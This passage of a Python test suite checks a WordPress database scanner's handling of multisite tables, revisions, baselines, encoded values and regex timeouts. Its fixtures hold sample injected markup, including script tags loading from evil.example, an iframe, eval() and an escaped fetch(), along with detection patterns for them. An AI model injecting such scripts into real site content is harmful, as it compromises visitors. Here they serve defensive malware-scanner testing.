        cls.user_meta = cls.insert('usermeta', user_id='1', meta_key='x',
                                   meta_value=cls.SCRIPT)
        cls.rule_set = load_database_rules(DEFAULT_RULES_FILE)

    @classmethod
    def tearDownClass(cls):
        with cls.connection.cursor() as cursor:
            for table in cls.SITE_TABLES:
                cursor.execute(f'DROP TABLE IF EXISTS {cls.prefix}2_{table}')
        super().tearDownClass()

    def _check(self, **options) -> None:
        """
        @param options Arguments for DatabaseScanner.
        """
        rows = [(table, key) for table, key, _rule
                in self.scan(self.rule_set, **options)]
        # The revision on site 2 and its postmeta are left out, as on the
        # main site.
        self.assertEqual(sorted(rows), sorted([
                ('posts', self.main_post),
                ('2_posts', self.site_post),
                ('usermeta', self.user_meta)
            ]))

    def test_every_site_scanned(self):
        self._check()

    def test_every_site_scanned_by_workers(self):
        self._check(workers=2)


class TestRevisions(SiteTestCase):
    """Revisions, apart from autosaves, are left out unless asked for."""

    SCRIPT = '<script src="https://evil.example/r.js"></script>'

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.post = cls.insert('posts', post_name='a-post',
                              post_content=cls.SCRIPT)
        cls.revision = cls.insert('posts', post_name='7-revision-v1',
                                  post_type='revision',
                                  post_content=cls.SCRIPT)
        cls.autosave = cls.insert('posts', post_name='7-autosave-v1',
                                  post_type='revision',
                                  post_content=cls.SCRIPT)
        cls.revision_meta = cls.insert('postmeta', post_id=cls.revision,
                                       meta_key='x', meta_value=cls.SCRIPT)
        cls.autosave_meta = cls.insert('postmeta', post_id=cls.autosave,
                                       meta_key='x', meta_value=cls.SCRIPT)
        cls.rule_set = load_database_rules(DEFAULT_RULES_FILE)

    def _rows(self, **options) -> Set[Tuple[str, int]]:
        """
        @param options Arguments for DatabaseScanner.
        @return The reported rows as (table, key).
        """
        return {(table, key) for table, key, _rule
                in self.scan(self.rule_set, **options)}

    def _skipping(self, **options) -> Set[str]:
        """
        @param options Arguments for DatabaseScanner.
        @return The messages the scan logs about skipping revisions in this
                test's tables.
        """
        with self.assertLogs(log, VERBOSE) as logs:
            # assertLogs fails when nothing at all is logged.
            log.log(VERBOSE, 'Scan started')
            self.scan(self.rule_set, **options)
        return {record.getMessage() for record in logs.records
                if 'revisions in ' + self.prefix in record.getMessage()}

    def test_revisions_left_out(self):
        """
        By default, revisions other than autosaves are not scanned, and the
        scan says so for the posts table and the postmeta table.
        """
        self.assertEqual(self._rows(), {
                ('posts', self.post),
                ('posts', self.autosave),
                ('postmeta', self.autosave_meta)
            })
        self.assertEqual(self._skipping(), {
                f'Skipping post revisions in {self.prefix}posts',
                'Skipping the postmeta of post revisions in '
                f'{self.prefix}postmeta'
            })

    def test_revisions_included_on_request(self):
        """include_revisions scans every revision and its postmeta."""
        expected = {
                ('posts', self.post),
                ('posts', self.revision),
                ('posts', self.autosave),
                ('postmeta', self.revision_meta),
                ('postmeta', self.autosave_meta)
            }
        self.assertEqual(self._rows(include_revisions=True), expected)
        self.assertEqual(
                self._rows(include_revisions=True, workers=2),
                expected
            )
        self.assertEqual(self._skipping(include_revisions=True), set())


class TestBaseline(SiteTestCase):
    """
    A row is reported with every match of every rule, under its most severe
    match that the baseline does not accept, and left out once all its rules
    are accepted.
    """

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.post = cls.insert(
                'posts',
                post_content='<script>eval(a)</script> <script>b</script> '
                             '<iframe src="https://evil.example/"></iframe>'
            )
        cls.option = 'widget_custom'
        cls.insert('options', option_name=cls.option,
                   option_value='<script>c</script>')

    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.path = os.path.join(directory.name, 'baseline.csv').encode()

    def _rule_set(
                self,
                *identifiers: int,
                versions: Optional[Dict[int, int]] = None
            ) -> DatabaseRuleSet:
        """
        @param identifiers The rules to include, of 1 (eval, a failure),
                           2 (script) and 3 (iframe), both warnings.
        @param versions    Rule => its version, for those not at version 1.
        """
        patterns = {
                1: ('eval\\(', 'failure'),
                2: ('<script', 'warning'),
                3: ('<iframe', 'warning')
            }
        rule_set = DatabaseRuleSet()
        for identifier in identifiers:
            pattern, severity = patterns[identifier]
            rule_set.add_rule(DatabaseRule(
                    identifier,
                    {'kind': 'regex', 'pattern': pattern},
                    f'Rule {identifier}',
                    severity,
                    version=(versions or {}).get(identifier, 1)
                ))
        return rule_set

    def _scan(
                self,
                rule_set: DatabaseRuleSet,
                baseline: Optional[DatabaseBaseline] = None
            ) -> Tuple[Dict[Tuple[str, str], DatabaseScanResult], int]:
        """
        @return The reported rows by (table without prefix, key), and the
                number of rows left out as accepted.
        """
        connection = self.database.connect()
        try:
            scanner = DatabaseScanner(rule_set, baseline=baseline)
            results = {
                    (result.table[len(self.prefix):], result.key): result
                    for result in scanner.scan(connection)
                }
        finally:
            connection.connection.close()
        return results, scanner.accepted_count

    def _accept_all(self, rule_set: DatabaseRuleSet) -> Tuple[int, int]:
        """
        Accepts every match the rules find, as --update-baseline does.

        @return As save() returns it: the rules accepted and their rows.
        """
        baseline = DatabaseBaseline(self.path)
        results, _accepted = self._scan(rule_set, baseline)
        for result in results.values():
            baseline.accept(result)
        return baseline.save()

    def test_accepted_rules_and_rows_counted(self):
        """
        Saving counts each rule accepted in a row once, however many times
        it matches there, and the rows they are in.
        """
        self.assertEqual(self._accept_all(self._rule_set(1, 2, 3)), (4, 2))
        self.assertEqual(self._accept_all(self._rule_set(1, 2, 3)), (0, 0))

    def test_every_match_listed(self):
        """
        A row comes under its most severe rule and lists every place each
        rule matches it, in rule ID order.
        """
        results, accepted = self._scan(self._rule_set(1, 2, 3))
        post = results[('posts', str(self.post))]
        self.assertEqual(post.rule.identifier, 1)
        self.assertEqual(post.match, ('post_content', 8, 13))
        self.assertEqual(
                [(match.rule.identifier, match.column, match.start,
                  match.end, match.accepted) for match in post.matches],
                [(1, 'post_content', 8, 13, False),
                 (2, 'post_content', 0, 7, False),
                 (2, 'post_content', 25, 32, False),
                 (3, 'post_content', 44, 51, False)]
            )
        self.assertEqual(results[('options', self.option)].rule.identifier, 2)
        self.assertEqual(accepted, 0)

    def test_accepted_rows_left_out(self):
        """Rows whose every rule is accepted are left out and counted."""
        rule_set = self._rule_set(1, 2, 3)
        self._accept_all(rule_set)
        results, accepted = self._scan(rule_set, DatabaseBaseline(self.path))
        self.assertEqual(results, {})
        self.assertEqual(accepted, 2)

    def test_new_rule_reports_row_again(self):
        """
        A rule not accepted in a row brings the row back under that rule,
        with only that rule's matches.
        """
        self._accept_all(self._rule_set(1, 2))
        results, accepted = self._scan(
                self._rule_set(1, 2, 3), DatabaseBaseline(self.path)
            )
        self.assertEqual(list(results), [('posts', str(self.post))])
        post = results[('posts', str(self.post))]
        self.assertEqual(post.rule.identifier, 3)
        self.assertEqual(post.match, ('post_content', 44, 51))
        self.assertEqual(
                [match.rule.identifier for match in post.matches], [3]
            )
        self.assertEqual(accepted, 1)

    def test_file_rows(self):
        """
        The file holds one line per rule and row, naming the database by
        server, port and name, beside the rule's version, severity and
        description; accepting again adds nothing.
        """
        rule_set = self._rule_set(1, 2, 3)
        self._accept_all(rule_set)
        self._accept_all(rule_set)
        with open(self.path, newline='', encoding='utf-8-sig') as file:
            lines = list(csv.DictReader(file))
        self.assertEqual(
                {(line['version'], line['severity'], line['description'])
                 for line in lines},
                {('1', 'failure', 'Rule 1'), ('1', 'warning', 'Rule 2'),
                 ('1', 'warning', 'Rule 3')}
            )
        rows = sorted(
                (line['database'], line['table'], line['row'], line['rule'])
                for line in lines
            )
        database = f'{HOST}:{PORT}/{self.database_name}'
        self.assertEqual(rows, sorted([
                (database, f'{self.prefix}posts', str(self.post), '1'),
                (database, f'{self.prefix}posts', str(self.post), '2'),
                (database, f'{self.prefix}posts', str(self.post), '3'),
                (database, f'{self.prefix}options', self.option, '2')
            ]))

    def test_raised_version_reports_rows_again(self):
        """
        Raising a rule's version brings back the rows it was accepted in,
        with that rule alone.
        """
        self._accept_all(self._rule_set(1, 2, 3))
        results, _accepted = self._scan(
                self._rule_set(1, 2, 3, versions={2: 2}),
                DatabaseBaseline(self.path)
            )
        self.assertEqual(
                sorted(results),
                sorted([('posts', str(self.post)), ('options', self.option)])
            )
        for result in results.values():
            self.assertEqual(
                    {match.rule.identifier for match in result.matches}, {2}
                )

    def test_older_file_accepts_nothing_and_is_moved_aside(self):
        """
        A baseline file without the version column, from before rule IDs
        were names, accepts nothing, and accepting again moves it aside.
        """
        database = f'{HOST}:{PORT}/{self.database_name}'
        old = (
                '\ufeffdatabase,table,row,rule,description\r\n'
                f'{database},{self.prefix}options,{self.option},2,Rule 2\r\n'
            )
        with open(self.path, 'w', newline='', encoding='utf-8') as file:
            file.write(old)
        rule_set = self._rule_set(2)
        results, accepted = self._scan(rule_set, DatabaseBaseline(self.path))
        self.assertIn(('options', self.option), results)
        self.assertEqual(accepted, 0)
        self._accept_all(rule_set)
        with open(self.path + b'.old', newline='', encoding='utf-8') as file:
            self.assertEqual(file.read(), old)
        with open(self.path, newline='', encoding='utf-8-sig') as file:
            self.assertEqual(next(csv.reader(file)), COLUMNS)


class TestDecodedPlaces(SiteTestCase):
    """
    Markup a plugin stores encoded and prints decoded is matched decoded:
    HTML entities in the places of DECODED_PLACES, JSON escapes and base64
    in any value.
    """

    ENTITIES = '&lt;script src="https://evil.example/t.js"&gt;&lt;/script&gt;'

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.listed_option = cls.insert(
                'options', option_name='cookie_notice_options',
                option_value=cls.ENTITIES
            )
        cls.insert('options', option_name='blogdescription',
                   option_value=cls.ENTITIES)
        cls.campaign = cls.insert('posts', post_type='omapi',
                                  post_content=cls.ENTITIES)
        cls.insert('posts', post_content=cls.ENTITIES)
        cls.escaped = cls.insert(
                'postmeta', post_id=1, meta_key='_elementor_data',
                meta_value='[{"settings":{"html":"\\u003cscript\\u003e'
                           'fetch(1)\\u003c/script\\u003e"}}]'
            )
        cls.encoded = cls.insert(
                'postmeta', post_id=1, meta_key='cache',
                meta_value=base64.b64encode(
                    b'<script src="https://evil.example/t.js"></script>'
                ).decode()
            )
        cls.rule_set = load_database_rules(DEFAULT_RULES_FILE)

    def test_decoded_where_printed_decoded(self):
        """
        The listed option, the OptinMonster campaign, the escaped widget and
        the base64-encoded script are reported decoded; the same entities
        elsewhere are not. Only the base64 match comes with its decoded text.
        """
        found = {}
        decoded = {}
        connection = self.database.connect()
        try:
            for result in DatabaseScanner(self.rule_set).scan(connection):
                found[(result.table[len(self.prefix):], result.key)] = {
                        match.decoding for match in result.matches
                    }
                for match in result.matches:
                    if match.decoded_text is not None:
                        decoded[result.key] = match.decoded_text[
                                match.decoded_start:match.decoded_end
                            ]
        finally:
            connection.connection.close()
        escapes = 'JSON and JavaScript escapes'
        self.assertEqual(found, {
                ('options', 'cookie_notice_options'): {'HTML entities'},
                ('posts', str(self.campaign)): {'HTML entities'},
                ('postmeta', str(self.escaped)): {escapes},
                ('postmeta', str(self.encoded)): {'base64'}
            })
        self.assertEqual(list(decoded), [str(self.encoded)])
        self.assertTrue(decoded[str(self.encoded)].startswith('<script'))


class TestEveryTable(SiteTestCase):
    """
    Every table of the database is scanned, every text column of it, apart
    from the log tables of SKIPPED_LOG_TABLES.
    """

    SCRIPT = '<script src="https://evil.example/t.js"></script>'

    # Table without prefix => its columns, each created with one row holding
    # SCRIPT in its text column.
    EXTRA_TABLES = {
            'hfcm_scripts': 'script_id int NOT NULL AUTO_INCREMENT '
                            'PRIMARY KEY, snippet longtext',
            'wfHits': 'id int NOT NULL AUTO_INCREMENT PRIMARY KEY, UA text',
            '2_statify': 'id int NOT NULL AUTO_INCREMENT PRIMARY KEY, '
                         'target varchar(255)',
            'livestream': 'id int NOT NULL AUTO_INCREMENT PRIMARY KEY, '
                          'body text',
            # A unique key that may hold NULL, which MySQL does not report
            # as a primary key, beside a column that is not text.
            'uniquekey': "code varchar(20) DEFAULT 'a', n int DEFAULT 3, "
                         'UNIQUE KEY code (code), body text',
            'autoincrement': 'id int NOT NULL AUTO_INCREMENT, '
                             'n int DEFAULT 3, KEY id (id), body text',
            'numbers': 'calendar_id int NOT NULL DEFAULT 7, body text',
            'nokey': 'body text',
            # Columns of DESCRIBING_COLUMNS, one named in other capitals.
            'ordermeta': 'meta_id int NOT NULL AUTO_INCREMENT PRIMARY KEY, '
                         'order_id int DEFAULT 4, User_ID int DEFAULT 5, '
                         "meta_key varchar(255) DEFAULT '_note', "
                         'meta_value text',
            'keylessmeta': "meta_key varchar(255) DEFAULT '_note', "
                           'meta_value text'
        }

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        with cls.connection.cursor() as cursor:
            for table, columns in cls.EXTRA_TABLES.items():
                cursor.execute(
                        f'CREATE TABLE {cls.prefix}{table} ({columns}) '
                        'DEFAULT CHARSET=utf8mb4'
                    )
                column = columns.split(', ')[-1].split()[0]
                cursor.execute(
                        f'INSERT INTO {cls.prefix}{table} ({column}) '
                        'VALUES (%s)',
                        (cls.SCRIPT,)
                    )
            # The same text in a row that differs only in a number.
            cursor.execute(
                    f'INSERT INTO {cls.prefix}numbers (calendar_id, body) '
                    'VALUES (8, %s)',
                    (cls.SCRIPT,)
                )
        cls.rule_set = load_database_rules(DEFAULT_RULES_FILE)

    def test_tables_scanned_and_skipped(self):
        """
        A plugin's table is scanned, as is a table whose name only ends in a
        listed name; a listed log table is skipped, also as a network site's
        copy. A row of a table without a primary key is named by a checksum.
        """
        found = {table: key for table, key, _rule in self.scan(self.rule_set)}
        self.assertEqual(found.get('hfcm_scripts'), '1')
        self.assertEqual(found.get('livestream'), '1')
        self.assertNotIn('wfHits', found)
        self.assertNotIn('2_statify', found)
        self.assertRegex(found.get('nokey', ''), r'^sha1:[0-9a-f]{40}$')

    def test_log_tables_included_on_request(self):
        """include_log_tables scans the listed log tables too."""
        found = {table for table, _key, _rule
                 in self.scan(self.rule_set, include_log_tables=True)}
        self.assertIn('wfHits', found)
        self.assertIn('2_statify', found)
        self.assertIn('livestream', found)

    def test_key_columns_named(self):
        """
        A row is identified by its table's primary key, else its unique key,
        else its auto-increment column, else a checksum of the whole row,
        and found by those columns or else by its columns that are not text,
        then by the columns of DESCRIBING_COLUMNS it has.
        """
        key_columns = {}
        name_columns = {}
        connection = self.database.connect()
        try:
            for result in DatabaseScanner(self.rule_set).scan(connection):
                key_columns[result.table[len(self.prefix):]] = \
                    result.key_columns
                name_columns[result.table[len(self.prefix):]] = \
                    result.name_columns
        finally:
            connection.connection.close()
        self.assertEqual(key_columns.get('hfcm_scripts'), ['script_id'])
        self.assertEqual(key_columns.get('uniquekey'), ['code'])
        self.assertEqual(key_columns.get('autoincrement'), ['id'])
        self.assertEqual(name_columns.get('autoincrement'), ['id'])
        self.assertEqual(key_columns.get('numbers'), [])
        self.assertEqual(name_columns.get('numbers'), ['calendar_id'])
        self.assertEqual(key_columns.get('nokey'), [])
        self.assertEqual(name_columns.get('nokey'), [])
        self.assertEqual(key_columns.get('ordermeta'), ['meta_id'])
        self.assertEqual(name_columns.get('ordermeta'),
                         ['meta_id', 'User_ID', 'meta_key'])
        self.assertEqual(key_columns.get('keylessmeta'), [])
        self.assertEqual(name_columns.get('keylessmeta'), ['meta_key'])
        found = {table: key for table, key, _rule in self.scan(self.rule_set)}
        self.assertEqual(found.get('uniquekey'), 'a')
        self.assertEqual(found.get('autoincrement'), '1')
        numbers = [key for table, key, _rule in self.scan(self.rule_set)
                   if table == 'numbers']
        self.assertEqual(len(set(numbers)), 2, numbers)
        self.assertRegex(numbers[0], r'^sha1:[0-9a-f]{40}$')

    def test_shared_database_scanned_once(self):
        """A database two sites share is scanned once by one scanner."""
        scanner = DatabaseScanner(self.rule_set)
        first = list(scanner.scan(self.database))
        second = list(scanner.scan(self.database))
        self.assertTrue(first)
        self.assertEqual(second, [])
        self.assertEqual(scanner.scan_count, 1)


class TestTimeLimit(SiteTestCase):
    """
    A rule whose time on a value runs out is reported as a warning, and the
    other rules still report the row.
    """

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        # Forty a and then cb, on which (?:a+)+b backtracks without end.
        stalling = 'a' * 40 + 'cb'
        cls.both = cls.insert('options', option_name='both',
                              option_value=stalling + ' eval(x)')
        cls.stalled = cls.insert('options', option_name='stalled',
                                 option_value=stalling)

    def setUp(self):
        if not matching.CPU_TIMER:
            self.skipTest('no timer counting CPU time')
        # A short floor keeps the test quick, in the worker processes too,
        # which are forked with it.
        floor = mock.patch.object(matching, 'LIMIT_FLOOR', 0.2)
        floor.start()
        self.addCleanup(floor.stop)
        self.rule_set = DatabaseRuleSet()
        for identifier, pattern in (
                    ('a-stall', '(?:a+)+b'), ('eval', 'eval\\(')
                ):
            self.rule_set.add_rule(DatabaseRule(
                    identifier, {'kind': 'regex', 'pattern': pattern},
                    f'Rule {identifier}', 'failure'
                ))

    def _results(self, workers: int) -> Dict[int, DatabaseScanResult]:
        """
        @param workers The worker processes the scan uses.
        @return The reported options by option_id.
        """
        connection = self.database.connect()
        try:
            return {
                    result.row['option_id']: result
                    for result in DatabaseScanner(
                        self.rule_set, workers=workers
                    ).scan(connection)
                }
        finally:
            connection.connection.close()

    def test_stopped_rule_reported_as_warning(self):
        """
        A row another rule matches is reported under it as a failure, with
        the stopped rule as a warning; a row only the stopped rule is in is
        reported under it as a warning. The stopped rule, a failure, comes
        first in the rules' order. Worker processes report the same.
        """
        for workers in (1, 2):
            with self.subTest(workers=workers):
                results = self._results(workers)
                both = results[self.both]
                self.assertEqual((both.rule.identifier, both.severity),
                                 ('eval', 'failure'))
                self.assertEqual(
                        [(match.rule.identifier, match.severity,
                          match.stopped is not None)
                         for match in both.matches],
                        [('a-stall', 'warning', True),
                         ('eval', 'failure', False)]
                    )
                stalled = results[self.stalled]
                self.assertEqual(
                        (stalled.rule.identifier, stalled.severity),
                        ('a-stall', 'warning')
                    )
